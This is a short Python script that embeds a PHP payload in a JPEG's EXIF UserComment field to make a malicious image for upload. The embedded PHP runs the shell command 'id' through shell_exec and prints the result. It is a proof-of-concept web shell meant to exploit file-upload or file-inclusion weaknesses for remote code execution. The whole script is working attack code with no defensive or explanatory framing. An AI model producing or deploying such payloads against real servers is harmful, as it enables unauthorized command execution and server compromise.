from PIL import Image
import piexif

# Read the image
img = Image.open('jpg.jpg')

# PHP code to inject
php_code = '''<?php
// Execute the 'id' command and capture the output
$output = shell_exec('id');

// Display the output
echo "<pre>$output</pre>";
?>'''

# Try to load existing EXIF data or create new
try:
    exif_dict = piexif.load(img.info.get('exif', b''))
except:
    exif_dict = {"0th": {}, "Exif": {}, "GPS": {}, "1st": {}, "thumbnail": None}

# Add comment to EXIF (UserComment)
exif_dict['Exif'][piexif.ExifIFD.UserComment] = php_code.encode('utf-8')

# Convert to bytes
exif_bytes = piexif.dump(exif_dict)

# Save with new EXIF data
img.save('jpg_with_comment.jpg', exif=exif_bytes)
print("PHP code added to image comment field successfully!")
print(f"Output file: jpg_with_comment.jpg")
